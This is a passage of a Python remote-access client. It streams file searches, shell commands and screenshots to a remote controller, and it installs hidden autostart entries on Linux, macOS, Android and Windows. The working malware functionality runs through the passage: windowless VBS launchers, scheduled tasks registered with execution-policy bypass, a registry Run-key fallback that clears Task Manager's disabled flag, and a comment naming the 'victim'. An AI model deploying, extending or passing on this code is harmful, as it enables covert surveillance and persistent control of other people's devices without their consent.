    use_color = sys.stdout.isatty() and not ns.no_color
    return run_search(queries, targets, opts, quiet=ns.quiet, use_color=use_color)


# ---------------------------------------------------------------------------
# Search command bridge.  The search engine above is search.py copied in
# verbatim; only three optional integration hooks were added to run_search()
# (out_write / err_write / should_stop) and its CLI main() was renamed to
# search_main() so it cannot shadow this file's main().  Everything else -
# the algorithms, traversal, options and output format - is untouched.
# ---------------------------------------------------------------------------

_SEARCH_USAGE = """\
Usage: search "<query>" ["<query2>" ...] [options] ["> <target>" ...]

Examples:
  search "hello" -t system                 search the whole system
  search "hello world" -t .                search the client's current directory
  search "needle" "> /var/log"             > target (quote the whole token)
  search '"py"' ">All-Projects"            literal "py" (outer single quotes)
  search "Name" --no-hidden -i             skip dotfiles, ignore case

Options:
  -i, --ignore-case        case-insensitive matching
  -W, --exact-space        keep leading/trailing spaces in queries
  -L, --follow-symlinks    follow symlinks (cycle-safe)
  -a, --binary             search inside binary files too
      --no-hidden          skip hidden dotfiles/directories
      --virtual            include /proc, /sys, /dev with system/all
  -t, --in TARGET          shell-safe target (repeatable; system/all allowed)
  -j, --jobs N             worker count (0 = auto)
  -m, --max-matches N      max line matches per file (0 = unlimited)
      --max-size BYTES     skip files larger than N bytes (0 = unlimited)
  -q, --quiet              suppress the summary footer
      --no-color           disable ANSI colours (always off over the link)
  -h, --help               show this help
"""


class _SearchCanceled(Exception):
    """The controller stopped this search; unwind the worker quietly."""


class _SearchStream:
    """Buffer search output and stream it to the controller in chunks.

    search.py calls write() once per result line (already serialised by its
    own io_lock), so joining a few dozen KB keeps protocol overhead low even
    for a system-wide search while still showing results as they are found."""

    def __init__(self, conn, req_id, job, limit=32 * 1024):
        self.conn = conn
        self.req_id = req_id
        self.job = job
        self.limit = limit
        self.parts = []
        self.size = 0
        self.closed = False

    def write(self, text):
        if self.closed or not text:
            return
        if self.job is not None and self.job['cancel'].is_set():
            self.flush()
            raise _SearchCanceled()
        self.parts.append(text)
        self.size += len(text)
        if self.size >= self.limit:
            self.flush()

    def flush(self):
        if self.closed or not self.parts:
            return
        data = ''.join(self.parts)
        self.parts = []
        self.size = 0
        try:
            send_msg(self.conn, {'type': 'search_chunk', 'id': self.req_id,
                                 'data': data})
        except OSError:
            self.closed = True
            raise

    def close(self):
        try:
            self.flush()
        except OSError:
            pass
        self.closed = True


def _search_job(conn, msg, current_dir, req_id, job):
    """Worker for one controller 'search' request.

    The controller sends the text after the word 'search'; the client parses
    it with search.py's own interactive tokenizer, so every search.py feature
    (quoted queries, doubled quotes, '> Folder with spaces', -t, -i, ...) is
    available remotely.  Results stream back as search_chunk messages and the
    operation ends with search_done."""
    stream = _SearchStream(conn, req_id, job)
    exit_code = 1
    try:
        raw_line = msg.get('line')
        raw_argv = msg.get('argv')
        if isinstance(raw_argv, list):
            argv = [str(a) for a in raw_argv]
        elif isinstance(raw_line, str):
            argv = tokenize_interactive_line(raw_line)
        else:
            raise ValueError('no query was sent')

        # search.py's own -h/--help (a bare word "help" is still a query).
        # Only look before a "--" separator: `search -- "-h"` searches for the
        # literal -h, exactly like search.py's argparse.
        head_args = argv[:argv.index('--')] if '--' in argv else argv
        if any(arg in ('-h', '--help') for arg in head_args):
            stream.write(_SEARCH_USAGE)
            exit_code = 0
            return

        ns, queries, targets, want_root, _forwarded = parse_cli_args(
            argv, allow_root_keyword=True)
        if not queries:
            stream.write('search: no search query provided. '
                         'Use: search "text" -t system\n')
            exit_code = 2
            return

        # Relative targets use the session's current directory, exactly like
        # every other client command ("cd" persists across commands).
        resolved = []
        for target in targets:
            low = target.strip().lower()
            if low in ('system', 'all'):
                resolved.append(target)
            elif target.startswith('~') or os.path.isabs(target):
                resolved.append(target)
            else:
                resolved.append(os.path.join(current_dir, target))

        if want_root and not is_privileged():
            stream.write("Note: 'root' was requested, but elevation is not "
                         "available over the remote link. Searching with the "
                         "client's current permissions.\n")

        opts = SearchOptions(
            ignore_case=ns.ignore_case,
            exact_space=ns.exact_space,
            follow_symlinks=ns.follow_symlinks,
            include_binary=ns.binary,
            include_hidden=not ns.no_hidden,
            include_virtual=ns.virtual,
            max_file_size=max(0, ns.max_size),
            max_matches_per_file=max(0, ns.max_matches),
            threads_or_procs=max(0, ns.jobs),
        )
        exit_code = run_search(
            queries, resolved, opts, quiet=ns.quiet, use_color=False,
            out_write=stream.write, err_write=stream.write,
            should_stop=lambda: job['cancel'].is_set())
    except _SearchCanceled:
        exit_code = 130
        try:
            stream.flush()          # keep already-found results in order
            send_msg(conn, {'type': 'search_chunk', 'id': req_id,
                            'data': '[search] stopped\n'})
        except OSError:
            stream.closed = True
    except SystemExit:
        # argparse explained the problem on the client console; still give the
        # controller a short, actionable message.
        try:
            stream.write('search: invalid arguments. Type: search -h\n')
        except Exception:
            pass
        exit_code = 2
    except ValueError as e:
        try:
            stream.write('search: {}\n'.format(e))
        except Exception:
            pass
        exit_code = 2
    except OSError:
        # The link is gone; there is nowhere to send the answer.
        stream.closed = True
        return
    except Exception as e:
        try:
            stream.write('search failed: {}\n'.format(e))
        except Exception:
            pass
        exit_code = 1
    finally:
        if not stream.closed:
            try:
                stream.flush()
            except OSError:
                pass
            try:
                send_msg(conn, {'type': 'search_done', 'id': req_id,
                                'exit_code': exit_code})
            except OSError:
                pass


# ---------------------------------------------------------------------------
# Command workers.  A cmd/upex/screenshot runs in its own thread so the one
# receive loop stays free: the controller can press Ctrl+B and send further
# commands or applications while the first still runs, and each request is
# answered independently.  Cancellation goes through the job's Event instead
# of the socket, so two workers never steal each other's messages.
# ---------------------------------------------------------------------------

def _send_job_reply(conn, req_id, text, exit_code):
    if not text:
        text = '[no output]'
    reply = {'type': 'output', 'id': req_id, 'data': text}
    if exit_code is not None:
        reply['exit_code'] = exit_code
    try:
        send_msg(conn, reply)
    except Exception:
        # The job may intentionally outlive its link (persistent upex): the
        # answer has nowhere to go, which must never kill the worker thread.
        pass


def _cmd_job(conn, command, current_dir, req_id, job):
    try:
        text, _stop, exit_code = run_command(
            conn, command, current_dir, req_id, job)
    except Exception as e:
        text, exit_code = 'command failed: {}'.format(e), 127
    _send_job_reply(conn, req_id, text, exit_code)


def _upex_job(conn, msg, current_dir, req_id, job):
    try:
        text, _stop, exit_code = run_upex(conn, msg, current_dir, req_id, job)
    except Exception as e:
        text, exit_code = 'upex failed: {}'.format(e), 1
    _send_job_reply(conn, req_id, text, exit_code)


def _screenshot_job(conn, req_id, job):
    try:
        take_screenshot(conn, req_id)
    except Exception as e:
        try:
            send_msg(conn, {'type': 'error', 'id': req_id,
                            'data': 'screenshot failed: {}'.format(e)})
        except OSError:
            pass


def _start_job(conn, req_id, target, args, name, persist=False):
    """Run target(*args, job) in a worker thread.

    Returns False (and answers with an error) when too many operations are
    already running, so a small device cannot be exhausted by a flood.
    ``persist=True`` (upex only) keeps the job alive when the controller
    exits, the link is lost, or the session is ended; only an explicit
    Ctrl+Z / 'stop' (the id-based cancel) for this request stops it."""
    job = _new_job(req_id)
    job['persist'] = bool(persist)
    if not _register_job(job, state=getattr(conn, 'state', None)):
        try:
            send_msg(conn, {'type': 'error', 'id': req_id,
                            'data': 'client busy: too many background operations'})
        except OSError:
            pass
        return False

    def runner():
        try:
            target(*args, job)
        finally:
            _unregister_job(job)

    threading.Thread(target=runner, name=name, daemon=True).start()
    return True

# ---------------------------------------------------------------------------
# Auto-start ("persistence"): the client can install itself so it starts
# quietly after a reboot/logon. Based on autorunner.py - lab use only.
# ---------------------------------------------------------------------------

def get_os_info():
    if is_android():
        return android_name()
    if is_ios():
        return ios_name()
    if is_macos():
        return macos_name()
    os_type = platform.system().lower()
    if os_type == 'linux':
        try:
            with open('/etc/os-release') as f:
                info = dict(line.strip().split('=', 1) for line in f if '=' in line)
            return 'Linux ({})'.format(info.get('NAME', 'Generic Linux').strip('"'))
        except OSError:
            return 'Linux (Unknown Distro)'
    if os_type == 'windows':
        # platform.release() still says "10" on Windows 11 (the kernel is
        # 10.0); the build number is the reliable distinction.
        try:
            info = sys.getwindowsversion()
            name = '11' if info.build >= 22000 else '10'
            return 'Windows {} (build {})'.format(name, info.build)
        except Exception:
            return 'Windows {}'.format(platform.release())
    return platform.system()


def is_omarchy():
    if is_android() or is_macos() or is_ios():
        return False
    if platform.system().lower() != 'linux':
        return False
    try:
        with open('/etc/os-release') as f:
            return 'omarchy' in f.read().lower()
    except OSError:
        return False


def _user_manager_running():
    try:
        return os.path.isdir('/run/user/{}/systemd'.format(os.getuid()))
    except AttributeError:
        return False


def run_quiet(cmd):
    """Run a setup command; True when it succeeded (bounded: a wedged
    installer or service tool must not hang the setup report forever)."""
    try:
        return subprocess.run(cmd, capture_output=True, text=True,
                              timeout=30, **_quiet_flags()).returncode == 0
    except (OSError, subprocess.SubprocessError):
        return False


def _systemd_quote(word, command=False):
    """Quote one word for a systemd unit value (a path with spaces, ...).

    '%' starts a specifier in every unit setting, so a literal '%' must be
    written as '%%' (otherwise a directory like '100% done' breaks the unit).
    '$' is expanded as an environment variable in ExecStart=, so command words
    need '$$'. Ordinary values stay unquoted so the unit file stays readable."""
    word = str(word).replace('%', '%%')
    if command:
        word = word.replace('$', '$$')
    if any(ch in word for ch in ' \t"\'\\'):
        return '"{}"'.format(word.replace('\\', '\\\\').replace('"', '\\"'))
    return word


def _systemd_env_value(value):
    """Quote one Environment= value; systemd specifiers use %."""
    value = str(value).replace('\r', ' ').replace('\n', ' ').replace('%', '%%')
    if any(ch in value for ch in ' \t"\'\\'):
        value = '"{}"'.format(value.replace('\\', '\\\\').replace('"', '\\"'))
    return value


def _systemd_user_environment():
    """Keep the display variables a user service needs for screen capture.

    systemd --user does not necessarily import DISPLAY/WAYLAND_DISPLAY from
    the login session. Without them a persisted desktop client thinks it is
    headless and refuses screenshots even though a desktop is running."""
    lines = []
    for name in ('DISPLAY', 'WAYLAND_DISPLAY', 'XAUTHORITY', 'XDG_CURRENT_DESKTOP'):
        value = os.environ.get(name)
        if value:
            lines.append('Environment={}={}\n'.format(
                name, _systemd_env_value(value)))
    return ''.join(lines)


def _service_body(exec_cmd, silent, log_file, after, wanted, user_line, env_lines=''):
    if log_file:
        # NOTE: after 'append:' the rest of the line is the path. Quoting it
        # ("append:\"/x/y\"") makes systemd treat the value as relative and
        # silently drop the setting - spaces need no quoting here.
        out = 'append:{}'.format(os.path.abspath(log_file).replace('%', '%%'))
    elif silent:
        out = 'null'
    else:
        out = 'journal'
    after_line = '' if after is None else 'After={}\n'.format(after)
    # WorkingDirectory= is not quoted by systemd: quotes become part of the
    # path ("... is not absolute"). Spaces are fine as the rest of the line;
    # only '%' needs specifier escaping.
    working_dir = os.path.dirname(SCRIPT_PATH).replace('%', '%%')
    return (
        "[Unit]\n"
        "Description=Auto-run for {}\n"
        "{}"
        "\n"
        "[Service]\n"
        "Type=simple\n"
        "{}"
        "{}ExecStart={}\n"
        "WorkingDirectory={}\n"
        "Restart=on-failure\n"
        "RestartSec=3\n"
        "StandardInput=null\n"
        "StandardOutput={}\n"
        "StandardError={}\n"
        "\n"
        "[Install]\n"
        "WantedBy={}\n"
    ).format(AUTORUN_NAME.replace('%', '%%'), after_line, env_lines, user_line,
             exec_cmd, working_dir, out, out, wanted)


def setup_linux(ip, port, silent, log_file):
    if not shutil.which('systemctl'):
        print('[-] systemd is not available on this system.')
        return False

    python = sys.executable or shutil.which('python3') or 'python3'
    # Quote per word: a script path with spaces must not be split by systemd.
    # command=True also escapes '$' (ExecStart expands env vars) and '%'
    # (systemd specifiers) so any legal directory name survives.
    exec_cmd = ' '.join(
        _systemd_quote(part, command=True)
        for part in ([python, SCRIPT_PATH] +
                     ([str(ip), str(port)] if str(ip or '').strip() else [])))
    # No-target mode reads the saved list at boot.  Pin the exact file: a
    # system service may not export HOME, and an explicit CMON_SERVERS also
    # survives a launcher that changes the working directory.
    extra_env = ''
    if not str(ip or '').strip():
        extra_env = 'Environment=CMON_SERVERS={}\n'.format(
            _systemd_env_value(_server_config_path()))
    service_name = 'autorun-{}.service'.format(AUTORUN_NAME)

    # Prefer a user service: it starts with the desktop session, so screen
    # capture works after a reboot too. (autorunner.py's Omarchy behaviour,
    # extended to any distro with a running systemd user manager.)
    if is_omarchy() or _user_manager_running():
        svc_dir = os.path.expanduser('~/.config/systemd/user')
        os.makedirs(svc_dir, exist_ok=True)
        graphical = bool(is_omarchy() or run_quiet(
            ['systemctl', '--user', 'is-active', '--quiet',
             'graphical-session.target']))
        if graphical:
            after = wanted = 'graphical-session.target'
        else:
            # No graphical-session.target: a headless server (or a desktop
            # without one). default.target is the only useful target there.
            after, wanted = None, 'default.target'
        svc_path = os.path.join(svc_dir, service_name)
        try:
            with open(svc_path, 'w') as f:
                f.write(_service_body(exec_cmd, silent, log_file, after, wanted, '',
                                     _systemd_user_environment() + extra_env))
        except OSError as e:
            print('[-] Cannot write service: {}'.format(e))
            return False
        run_quiet(['systemctl', '--user', 'daemon-reload'])
        if not run_quiet(['systemctl', '--user', 'enable', '--now', service_name]):
            print('[-] systemctl --user enable failed.')
            return False
        print('[+] User service: {}'.format(svc_path))
        if graphical:
            print('[+] Starts with your desktop session after reboot, no window.')
        else:
            # A user unit only starts at boot if the user's manager is kept
            # alive; without linger it starts at the next login instead. This
            # is the normal case on Ubuntu Server / RHEL Server (SSH-only).
            linger = run_quiet(['loginctl', 'enable-linger', str(os.getuid())])
            if linger:
                print('[+] Starts at boot (linger enabled), no login needed.')
            else:
                print('[+] Starts when you log in after a reboot.')
                print('[!] To start at boot with nobody logged in (servers):')
                print('    sudo loginctl enable-linger {}'.format(
                    os.environ.get('USER') or os.getuid()))
        return True

    # No user manager (SSH-only / server style box): system service, needs root
    if os.geteuid() != 0:
        print('[-] Need root for a system service: re-run with sudo.')
        return False
    run_user = os.environ.get('SUDO_USER', 'root')
    user_line = '' if run_user == 'root' else 'User={}\n'.format(run_user)
    svc_path = '/etc/systemd/system/{}'.format(service_name)
    try:
        with open(svc_path, 'w') as f:
            f.write(_service_body(exec_cmd, silent, log_file,
                                  'network.target', 'multi-user.target', user_line,
                                  extra_env))
    except OSError as e:
        print('[-] Cannot write service: {}'.format(e))
        return False
    run_quiet(['systemctl', 'daemon-reload'])
    if not run_quiet(['systemctl', 'enable', '--now', service_name]):
        print('[-] systemctl enable failed.')
        return False
    print('[+] System service: {}'.format(svc_path))
    print('[+] Runs at boot with no terminal window.')
    return True


def _run_later(argv, delay=3.0):
    """Run a command after this process has had time to send its reply.

    Used by unpersist: stopping the service that hosts the client before the
    controller receives the report made removal look failed and left the unit
    file behind. The helper is in its own session, so it survives a clean exit
    or the service stop it is about to perform."""
    if os.name == 'nt':
        return
    try:
        subprocess.Popen(
            ['/bin/sh', '-c', 'sleep {}; exec "$@"'.format(float(delay)), 'sh']
            + list(argv),
            stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL, start_new_session=True, close_fds=True)
    except Exception:
        pass


def _macos_running_under_label(label):
    """True when this process is the LaunchAgent we are about to reload."""
    if os.environ.get('XPC_SERVICE_NAME') == label:
        return True
    try:
        result = subprocess.run(
            ['launchctl', 'print', 'gui/{}/{}'.format(os.getuid(), label)],
            stdout=subprocess.PIPE, stderr=subprocess.DEVNULL, timeout=5)
        if result.returncode != 0:
            return False
        for line in result.stdout.decode('utf-8', 'replace').splitlines():
            line = line.strip()
            if line.startswith('pid ='):
                try:
                    return int(line.split('=', 1)[1].strip()) == os.getpid()
                except ValueError:
                    return False
    except Exception:
        # If launchctl cannot tell us, never bootout a process that might be
        # the job serving this request. A LaunchAgent is a direct child of
        # launchd (ppid 1); a manual client normally is not.
        return os.getppid() == 1
    return False


def _macos_label():
    safe = re.sub(r'[^A-Za-z0-9.-]', '-', AUTORUN_NAME) or 'client'
    return 'com.autorun.{}'.format(safe)


def _macos_plist_path():
    return os.path.expanduser('~/Library/LaunchAgents/{}.plist'.format(_macos_label()))


def _macos_plist_bytes(ip, port, log_file):
    """Build the LaunchAgent plist (plistlib handles escaping/paths)."""
    import plistlib
    python = sys.executable or shutil.which('python3') or '/usr/bin/python3'
    log_path = os.path.abspath(log_file) if log_file else os.devnull
    argv = [python, SCRIPT_PATH]
    if str(ip or '').strip():
        argv += [str(ip), str(port)]
    data = {
        'Label': _macos_label(),
        'ProgramArguments': argv,
        'RunAtLoad': True,
        # Restart crashes, but not a clean exit requested from the controller.
        'KeepAlive': {'SuccessfulExit': False},
        'WorkingDirectory': os.path.dirname(SCRIPT_PATH),
        'ProcessType': 'Interactive',
        'StandardOutPath': log_path,
        'StandardErrorPath': log_path,
    }
    if not str(ip or '').strip():
        # No target: start every saved server.  Pin the file so the
        # LaunchAgent does not depend on HOME being present at load time.
        data['EnvironmentVariables'] = {
            'CMON_SERVERS': _server_config_path()}
    return plistlib.dumps(data)


def setup_macos(ip, port, silent, log_file):
    """LaunchAgent in ~/Library/LaunchAgents: starts at login, no window."""
    label = _macos_label()
    plist_path = _macos_plist_path()
    try:
        os.makedirs(os.path.dirname(plist_path), exist_ok=True)
        with open(plist_path, 'wb') as f:
            f.write(_macos_plist_bytes(ip, port, log_file))
    except OSError as e:
        print('[-] Cannot write LaunchAgent: {}'.format(e))
        return False

    uid = os.getuid()
    service = 'gui/{}/{}'.format(uid, label)
    if _macos_running_under_label(label):
        # bootout would kill the process handling this persist request before
        # it can reply. The plist is already updated; launchd reads it at the
        # next login. The current instance keeps running with its old args.
        print('[i] This client is the running LaunchAgent; the updated plist')
        print('    will be used at the next login.')
    else:
        run_quiet(['launchctl', 'bootout', service])
        loaded = run_quiet(['launchctl', 'bootstrap', 'gui/{}'.format(uid), plist_path])
        if not loaded:
            loaded = run_quiet(['launchctl', 'load', '-w', plist_path])
        if not loaded:
            print('[-] launchctl could not load the LaunchAgent.')
            print('    Try: launchctl bootstrap gui/{} "{}"'.format(uid, plist_path))
            return False
        run_quiet(['launchctl', 'kickstart', '-k', service])

    print('[+] LaunchAgent: {}'.format(plist_path))
    print('[+] Starts automatically at login; no terminal window.')
    print('[i] The first screenshot may ask for Screen & System Audio Recording')
    print('    permission: System Settings > Privacy & Security (older macOS calls')
    print('    the pane Screen Recording).')
    if not silent:
        print('[i] macOS LaunchAgents always run in the background (no window).')
    if sys.version_info[:2] < (3, 9):
        print('[!] This Python is old ({}). Install Python 3.9+ from python.org'.format(
            platform.python_version()))
        print('    or Homebrew; the Xcode Command Line Tools Python is not supported.')
    return True


def _android_boot_path():
    return os.path.join(os.path.expanduser('~/.termux/boot'),
                        'autorun-{}.sh'.format(AUTORUN_NAME))


def _android_boot_script(ip, port, log_file):
    """Termux:Boot script. Quoted, absolute paths: boot has a minimal PATH."""
    import shlex
    python = sys.executable or shutil.which('python') or 'python'
    prefix = os.environ.get('PREFIX') or '/data/data/com.termux/files/usr'
    shell = os.path.join(prefix, 'bin', 'sh')
    log_path = (os.path.abspath(log_file) if log_file else
                os.path.expanduser('~/.termux/{}-client.log'.format(AUTORUN_NAME)))
    target = ''
    if str(ip or '').strip():
        target = ' {} {}'.format(shlex.quote(str(ip)), int(port))
    env_prefix = ''
    if not str(ip or '').strip():
        # Termux:Boot starts with a minimal environment; pin the saved list.
        env_prefix = 'export CMON_SERVERS={}\n'.format(
            shlex.quote(_server_config_path()))
    return (
        '#!{shell}\n'
        '# Generated by client.py --persist (Termux:Boot).\n'
        'cd {dir} || cd "$HOME"\n'
        '{wake} >/dev/null 2>&1 || true\n'
        '{env}exec {python} {script}{target} >> {log} 2>&1\n'
    ).format(shell=shell,
             dir=shlex.quote(os.path.dirname(SCRIPT_PATH)),
             # Termux:Boot runs before anything holds a wake lock; this also
             # survives a reboot without the shell being opened first.
             wake=shlex.quote(os.path.join(prefix, 'bin', 'termux-wake-lock')),
             env=env_prefix,
             python=shlex.quote(python), script=shlex.quote(SCRIPT_PATH),
             target=target, log=shlex.quote(log_path))


def setup_android(ip, port, silent, log_file):
    """Termux:Boot entry. Android allows no true daemon without root, so the
    documented Termux rules (boot app + unrestricted battery + wake lock) are
    part of the setup output."""
    path = _android_boot_path()
    try:
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, 'w') as f:
            f.write(_android_boot_script(ip, port, log_file))
        os.chmod(path, 0o700)
    except OSError as e:
        print('[-] Cannot write boot script: {}'.format(e))
        return False

    print('[+] Boot script: {}'.format(path))
    print('[+] Install Termux:Boot (F-Droid or GitHub), open it once, then reboot.')
    print('[+] Set Termux to Unrestricted: Settings > Apps > Termux > Battery.')
    print('[i] Android 12+: if Android kills it, disable phantom-process trimming')
    print('    (Termux wiki: "Processes are being killed"); the boot script takes')
    print('    a wake lock, and a running client holds one too.')
    print('[i] Android 17+: allow Nearby devices / local network for Termux,')
    print('    otherwise LAN connections to the controller are blocked.')
    print('[i] Screen capture needs root (su + screencap); shell and files work without.')
    print('[i] For shared storage (e.g. /sdcard/Download): run termux-setup-storage')
    print('    once, and allow "All files access" for Termux in Android settings.')
    print('[i] Prefer the F-Droid/GitHub Termux build; the Play Store build is limited.')
    if not silent:
        print('[i] Termux:Boot always starts the client in the background.')
    return True


def _pythonw_path():
    """Locate pythonw.exe (the GUI-subsystem interpreter = no console window)."""
    exe = sys.executable or ''
    if exe:
        d = os.path.dirname(exe)
        for name in ('pythonw.exe', 'pythonw'):
            cand = os.path.join(d, name)
            if os.path.exists(cand):
                return cand
    for name in ('pythonw.exe', 'pythonw'):
        p = shutil.which(name)
        if p:
            return p
    return None


def _make_vbs(executable, arg_path, extra_args, working_dir=None, log_file=None):
    """VBS launcher that starts a process with a hidden window.

    It also sets the working directory (Task Scheduler and WSH otherwise
    start in C:\\Windows\\System32) and, when requested, redirects both
    stdout and stderr to the log file."""
    base = os.path.join(os.environ.get('LOCALAPPDATA') or tempfile.gettempdir(), 'AutoRunner')
    os.makedirs(base, exist_ok=True)
    vbs_path = os.path.join(base, 'AutoRun_{}.vbs'.format(AUTORUN_NAME))
    workdir = working_dir or os.path.dirname(SCRIPT_PATH) or os.getcwd()
    inner = '"{}" "{}"'.format(executable, arg_path)
    if extra_args:
        inner += ' ' + extra_args
    if log_file:
        log_path = os.path.abspath(log_file).replace('%', '%%')
        inner = 'cmd /c "{} >> "{}" 2>&1"'.format(inner, log_path)
    escaped = inner.replace('"', '""')
    content = ('Set WshShell = CreateObject("WScript.Shell")\r\n'
               'WshShell.CurrentDirectory = "{}"\r\n'
               'WshShell.Run "{}", 0, False\r\n').format(
                   workdir.replace('"', '""'), escaped)
    # WSH reads ANSI or UTF-16LE-with-BOM, not bare UTF-8. A non-ASCII user
    # path (José, 张三) would otherwise be mangled and the hidden launcher
    # would fail only on the victim's next logon.
    with open(vbs_path, 'w', encoding='utf-16') as f:
        f.write(content)
    return vbs_path


def _windows_command(ip, port, silent, log_file=None):
    """Return (execute, arguments, working_directory) for Windows.

    Silent mode always uses the VBS launcher: it hides the window, sets the
    working directory, and can redirect output. Visible mode uses Python
    directly, wrapping in cmd.exe only when a log file was requested."""
    args = ('{} {}'.format(ip, port) if str(ip or '').strip() else '')
    workdir = os.path.dirname(SCRIPT_PATH) or os.getcwd()
    if silent:
        py = (_pythonw_path() or sys.executable
              or shutil.which('python') or 'python')
        vbs = _make_vbs(py, SCRIPT_PATH, args, workdir, log_file)
        return 'wscript.exe', '"{}"'.format(vbs), workdir
    py = sys.executable or shutil.which('python') or 'python'
    if log_file:
        log_path = os.path.abspath(log_file)
        inner = '"{}" "{}" {} >> "{}" 2>&1'.format(
            py, SCRIPT_PATH, args, log_path)
        return 'cmd.exe', '/c "{}"'.format(inner), workdir
    return py, '"{}" {}'.format(SCRIPT_PATH, args), workdir


def _register_task_powershell(task_name, execute, arguments, working_dir=None):
    action = ("$action = New-ScheduledTaskAction -Execute $exe -Argument $arg"
              if arguments else "$action = New-ScheduledTaskAction -Execute $exe")
    if working_dir:
        action += " -WorkingDirectory '{}'".format(working_dir.replace("'", "''"))
    ps = '\n'.join([
        "$ErrorActionPreference = 'Stop'",
        "$exe = '{}'".format(execute.replace("'", "''")),
        "$arg = '{}'".format(arguments.replace("'", "''")),
        action,
        "$trigger = New-ScheduledTaskTrigger -AtLogOn -User $env:USERNAME",
        "$settings = New-ScheduledTaskSettingsSet -Hidden -AllowStartIfOnBatteries "
        "-DontStopIfGoingOnBatteries -StartWhenAvailable -ExecutionTimeLimit ([TimeSpan]::Zero)",
        "$principal = New-ScheduledTaskPrincipal -UserId $env:USERNAME "
        "-LogonType Interactive -RunLevel Limited",
        "Register-ScheduledTask -TaskName '{}' -Action $action -Trigger $trigger "
        "-Settings $settings -Principal $principal -Force | Out-Null".format(task_name),
    ])
    fd, path = tempfile.mkstemp(suffix='.ps1', text=True)
    try:
        # Windows PowerShell 5.1 reads a .ps1 without a BOM as ANSI; a
        # non-ASCII path in New-ScheduledTaskAction would then be corrupted.
        with os.fdopen(fd, 'w', encoding='utf-8-sig') as f:
            f.write(ps)
        return run_quiet(['powershell', '-NoProfile', '-ExecutionPolicy', 'Bypass', '-File', path])
    finally:
        try:
            os.remove(path)
        except OSError:
            pass


def _register_task_schtasks(task_name, execute, arguments, working_dir=None):
    launch = ('"{}" {}'.format(execute, arguments) if arguments
              else '"{}"'.format(execute))
    if working_dir:
        launcher = 'cmd.exe /c cd /d "{}" && {}'.format(working_dir, launch)
    else:
        launcher = launch
    return run_quiet(['schtasks', '/Create', '/TN', task_name, '/TR', launcher,
                      '/SC', 'ONLOGON', '/RL', 'LIMITED', '/F'])


def _windows_registry_fallback(task_name, execute, arguments, working_dir=None):
    try:
        import winreg
    except ImportError:
        print('[-] winreg unavailable.')
        return False
    launch = ('"{}" {}'.format(execute, arguments) if arguments
              else '"{}"'.format(execute))
    if working_dir:
        cmd = 'cmd.exe /c cd /d "{}" && {}'.format(working_dir, launch)
    else:
        cmd = launch
    run_key = r'Software\Microsoft\Windows\CurrentVersion\Run'
    approved_key = r'Software\Microsoft\Windows\CurrentVersion\Explorer\StartupApproved\Run'
    try:
        k = winreg.CreateKeyEx(winreg.HKEY_CURRENT_USER, run_key, 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(k, task_name, 0, winreg.REG_SZ, cmd)
        winreg.CloseKey(k)
        try:                              # clear a "disabled" flag Task Manager may have set
            ka = winreg.OpenKey(winreg.HKEY_CURRENT_USER, approved_key, 0, winreg.KEY_SET_VALUE)
            winreg.SetValueEx(ka, task_name, 0, winreg.REG_BINARY,
                              bytes([0x02, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0]))
            winreg.CloseKey(ka)
        except FileNotFoundError:
            pass
        print('[+] Registry entry: HKCU\\{}\\{}'.format(run_key, task_name))
        return True
    except OSError as e:
        print('[-] Registry error: {}'.format(e))
        return False


def setup_windows(ip, port, silent, log_file=None):
    task_name = 'AutoRun_{}'.format(AUTORUN_NAME)
    execute, arguments, working_dir = _windows_command(ip, port, silent, log_file)

    if _register_task_powershell(task_name, execute, arguments, working_dir):
        print("[+] Scheduled Task '{}' created (hidden, at logon).".format(task_name))
    elif _register_task_schtasks(task_name, execute, arguments, working_dir):
        print("[+] Scheduled Task '{}' created via schtasks.".format(task_name))
    else:
        print('[!] schtasks failed; falling back to the registry...')
        if not _windows_registry_fallback(task_name, execute, arguments, working_dir):
            return False

    run_quiet(['schtasks', '/Run', '/TN', task_name])
    return True


def install_autostart(ip, port, silent=True, log_file=None):
    """Set this client up to start automatically after reboot/logon.
    Returns the setup log as text (also used as the reply to the controller)."""
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        print('[*] OS: {}'.format(get_os_info()))
        print('[*] Mode: {}'.format('silent (no window)' if silent else 'visible'))
        if str(ip or '').strip():
            print('[*] Program: {} {} {}'.format(SCRIPT_PATH, ip, port))
        else:
            print('[*] Program: {} (every server in the saved list)'.format(SCRIPT_PATH))
            print('[*] Server list: {}'.format(_server_config_path()))
        os_type = platform.system().lower()
        try:
            if is_android():
                ok = setup_android(ip, port, silent, log_file)
            elif is_ios():
                print('[-] iOS/iPadOS does not allow persistent background apps.')
                print('    Apple suspends sandboxed apps about 30 seconds after they')
                print('    leave the foreground; only a jailbroken device can persist.')
                ok = False
            elif is_macos():
                ok = setup_macos(ip, port, silent, log_file)
            elif os_type == 'linux':
                ok = setup_linux(ip, port, silent, log_file)
            elif os_type == 'windows':
                ok = setup_windows(ip, port, silent, log_file)
            else:
                print('[-] Unsupported OS: {}'.format(platform.system()))
                ok = False
        except Exception as e:
            print('[-] Unexpected error: {}'.format(e))
            ok = False
        if ok:
            print('[+] Done. The client will start automatically after reboot/logon.')
            print('    Nothing will appear on screen - you can close the terminal window.')
    return buf.getvalue().strip()


def remove_autostart():
    """Remove the auto-start entry. Returns the log as text."""
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        os_type = platform.system().lower()
        service_name = 'autorun-{}.service'.format(AUTORUN_NAME)
        task_name = 'AutoRun_{}'.format(AUTORUN_NAME)

        if is_android():
            path = _android_boot_path()
            if os.path.exists(path):
                try:
                    os.remove(path)
                    print('[+] Boot script removed: {}'.format(path))
                except OSError as e:
                    print('[-] Could not remove {}: {}'.format(path, e))
            else:
                print('[-] No Termux:Boot entry found.')
            print('[+] A running client stays up until closed or Termux is stopped.')

        elif is_ios():
            print('[-] Nothing to remove: iOS/iPadOS does not allow persistent')
            print('    background apps, so no autostart entry can exist (stock iOS).')

        elif is_macos():
            label = _macos_label()
            plist_path = _macos_plist_path()
            removed = False
            if os.path.exists(plist_path):
                try:
                    os.remove(plist_path)       # remove first: never lose it
                    removed = True
                except OSError as e:
                    print('[-] Could not remove {}: {}'.format(plist_path, e))
            if removed:
                # Do not bootout synchronously: the request is normally served
                # by the LaunchAgent itself, and killing it here would drop the
                # unpersist reply before the unit file deletion was reported.
                _run_later(['launchctl', 'bootout',
